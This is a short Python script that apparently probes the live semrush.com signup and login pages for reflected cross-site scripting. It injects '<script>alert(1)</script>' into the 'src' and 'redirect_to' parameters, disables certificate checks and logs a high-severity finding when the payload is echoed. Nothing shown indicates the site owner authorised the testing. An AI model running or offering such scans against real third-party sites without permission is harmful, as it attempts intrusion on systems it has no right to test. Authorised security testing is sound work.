import sys, os, json, asyncio, httpx
os.environ["PYTHONUTF8"] = "1"
os.environ["PYTHONIOENCODING"] = "utf-8"
if sys.platform == "win32":
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

async def main():
    findings = []
    params = [
        {"url": "https://semrush.com/signup/", "param": "src"},
        {"url": "https://semrush.com/signup/", "param": "redirect_to"},
        {"url": "https://semrush.com/login/", "param": "src"},
    ]
    print("Starting...", flush=True)
    async with httpx.AsyncClient(verify=False, follow_redirects=True, timeout=10) as client:
        for p in params:
            try:
                # XSS test
                import urllib.parse
                payload = "<script>alert(1)</script>"
                test_url = f"{p['url']}?{p['param']}={urllib.parse.quote(payload)}"
                resp = await client.get(test_url, timeout=8)
                body = resp.content.decode("utf-8", errors="replace")
                print(f"  XSS test: {p['param']} -> status={resp.status_code} size={len(body)}", flush=True)
                if payload in body:
                    findings.append({"type": "XSS", "severity": "high", "location": test_url})
            except BaseException as e:
                print(f"  Error: {type(e).__name__}: {str(e)[:100]}", flush=True)
    
    print(f"Done. Findings: {len(findings)}", flush=True)

asyncio.run(main())
